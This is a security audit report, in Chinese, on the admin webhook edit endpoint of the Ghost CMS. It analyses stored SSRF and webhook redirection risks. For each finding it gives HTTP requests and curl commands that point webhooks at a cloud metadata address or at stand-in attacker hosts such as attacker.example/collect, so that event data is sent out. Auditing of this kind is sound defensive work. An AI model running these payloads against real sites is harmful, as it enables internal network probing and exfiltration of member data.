# 接口审计报告

## 1. 审计入口
- 审计函数：`api.webhooks.edit`
- 路由/URL：`PUT /ghost/api/admin/webhooks/:id`
- 文件位置：[routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):341
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求头 | `Authorization` | 管理 API 鉴权链 | `Ghost <jwt>` | 是 | 后台 token |
| Cookie | `ghost-admin-api-session` | session 鉴权 | Cookie | 是 | 后台会话 |
| 路径参数 | `id` | `frame.options.id` | 字符串 | 是 | 目标 webhook 主键 |
| JSON Body | `webhooks[0].name` | `data.webhooks[0]` | 字符串 | 是 | 可选 |
| JSON Body | `webhooks[0].event` | `data.webhooks[0]` | 字符串 | 是 | 可选，影响未来触发条件 |
| JSON Body | `webhooks[0].target_url` | `data.webhooks[0]` | URL 字符串 | 是 | 核心外联目标 |
| JSON Body | `webhooks[0].secret` | `data.webhooks[0]` | 字符串 | 是 | 用于回调签名 |
| JSON Body | `webhooks[0].api_version` | `data.webhooks[0]` | 字符串 | 是 | 可选 |
| 集成上下文 | `context.integration.id` | `mw.authAdminApi` 生成 | 标识符 | 间接可控 | integration 模式下用于归属校验 |

## 3. 数据流分析
1. 路由定义位于 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):341：
   `router.put('/webhooks/:id', mw.authAdminApi, http(api.webhooks.edit));`
2. 请求先经过 `mw.authAdminApi`。
3. endpoint 位于 [webhooks.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/webhooks.js)：
   - 声明允许编辑字段：`name`、`event`、`target_url`、`secret`、`api_version`
   - 在 `permissions.before` 中，如果使用 integration 上下文，会读取当前 webhook，并校验其 `integration_id` 必须属于当前 integration
4. 通过权限检查后，代码直接执行：
   `models.Webhook.edit(data.webhooks[0], {...options, require: true});`
5. 该接口不会立即向 `target_url` 发请求，但会把新的 `target_url` 持久化到 webhook 记录中。
6. 后续一旦对应事件发生，[webhook-trigger.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/webhooks/webhook-trigger.js) 会：
   - 读取最新 `target_url`
   - 构造 JSON payload 和可选 `X-Ghost-Signature`
   - 调用 `@tryghost/request(target_url, opts)` 发起 POST
7. 因此数据流本质是：
   `PUT /ghost/api/admin/webhooks/:id` -> 更新数据库中的 `target_url/event/secret` -> 后续事件 -> `WebhookTrigger.trigger()` -> 对新目标 URL 发 POST

## 4. 漏洞列表

### 漏洞 1: 可通过更新 `target_url` 把已有 webhook 重定向为新的 SSRF 目标
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  编辑接口允许直接修改 `target_url`。这意味着攻击者不需要新建 webhook，就能把一个已存在、合法且可能被频繁触发的 webhook 指向新的地址。之后 Ghost 会在对应事件发生时对新目标发起服务端 POST。当前静态代码路径中，触发请求使用的是 `@tryghost/request`，未体现 `request-external` 级别的私网/重定向保护，因此该接口属于明显的存储型 SSRF 配置面。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/webhooks/:id` -> `api.webhooks.edit` -> `models.Webhook.edit({target_url,...})` -> 后续事件 -> `WebhookTrigger.trigger()` -> `@tryghost/request(target_url, opts)`
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/webhooks/<id> HTTP/1.1
Host: example.com
Authorization: Ghost <valid-admin-token>
Content-Type: application/json

{
  "webhooks": [
    {
      "target_url": "http://169.254.169.254/latest/meta-data/",
      "event": "post.published"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s -X PUT \
  -H 'Authorization: Ghost <valid-admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"webhooks":[{"target_url":"https://attacker.example/collect","event":"post.published"}]}' \
  https://example.com/ghost/api/admin/webhooks/<id>
```
- 影响：
  可把现有 webhook 流量重定向到攻击者或内网目标，形成长期的服务端外联能力。
- 利用前提：
  需要具备 webhook 编辑权限，或后台已被接管。
- 现有防护：
  integration 模式下有归属校验。
- 绕过/失败原因分析：
  当前调用链未显示 `target_url` 的主机白名单或私网限制。

### 漏洞 2: 编辑接口允许同时修改 `event` 与 `target_url`，可借现有 webhook 槽位绑定更高频触发事件
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  除了改变目标地址，调用方还能修改 `event`。这使攻击者可以把原本低频的 webhook 改成高频事件，例如 `member.added`、`post.published` 等，再把目标指向自控接收器或内部地址，从而增加触发频率并放大流量、探测或数据外发价值。
- 漏洞触发数据流：
  `PUT /webhooks/:id` 更新 `event + target_url` -> 后续更高频事件发生 -> `WebhookTrigger.trigger()` 对新目标重复发 POST
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/webhooks/<id> HTTP/1.1
Host: example.com
Authorization: Ghost <valid-admin-token>
Content-Type: application/json

{
  "webhooks": [
    {
      "event": "member.added",
      "target_url": "https://attacker.example/member-events"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s -X PUT \
  -H 'Authorization: Ghost <valid-admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"webhooks":[{"event":"member.added","target_url":"https://attacker.example/member-events"}]}' \
  https://example.com/ghost/api/admin/webhooks/<id>
```
- 影响：
  可显著提高外发频率与数据收集价值，或增大对目标地址的压力。
- 利用前提：
  攻击者能编辑 webhook 且能诱发相应业务事件。
- 现有防护：
  仍仅依赖后台权限控制。
- 绕过/失败原因分析：
  如果运营流量很低，放大效果有限，但风险模型不变。

### 漏洞 3: 编辑路径未复用新增接口中的重复检查，便于“静默接管”现有 webhook
- 结论：可能存在
- 漏洞等级：低
- 漏洞原理：
  新增 webhook 时会检查 `event + target_url` 重复，但编辑路径直接调用 `models.Webhook.edit(...)`，在已审代码中没有看到同样的重复约束。虽然这不一定是直接漏洞，但它使攻击者更容易把现有 webhook 修改成与其他 webhook 冲突或替代的配置，降低异常被发现的机会。
- 漏洞触发数据流：
  `PUT /webhooks/:id` -> `models.Webhook.edit(...)`，未经过 `webhooksService.add()` 的重复检查
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/webhooks/<id> HTTP/1.1
Host: example.com
Authorization: Ghost <valid-admin-token>
Content-Type: application/json

{
  "webhooks": [
    {
      "event": "post.published",
      "target_url": "https://existing.example/hook"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s -X PUT \
  -H 'Authorization: Ghost <valid-admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"webhooks":[{"event":"post.published","target_url":"https://existing.example/hook"}]}' \
  https://example.com/ghost/api/admin/webhooks/<id>
```
- 影响：
  更偏运维与审计可见性风险，但会放大前两类问题的隐蔽性。
- 利用前提：
  需要具备编辑权限。
- 现有防护：
  可能依赖数据库层唯一约束；当前已审代码中未见明确体现。
- 绕过/失败原因分析：
  若数据库有唯一索引，此问题会部分收敛。

## 5. 待验证点
- 需要继续验证 `WebhookModel.edit()` 或数据库 schema 是否对 `event + target_url + integration_id` 有唯一约束。
- 需要确认 `target_url` 是否有限定协议、长度或 host 规则。
- 需要验证后台哪些角色可编辑 webhook。

## 6. 结论
这是一个高风险的外联配置接口。它允许把已有 webhook 的目标地址和触发事件改写为攻击者想要的组合，随后由 Ghost 在未来业务事件中代为向该地址发起服务端 POST，请按存储型 SSRF / 出站回调滥用面处理。
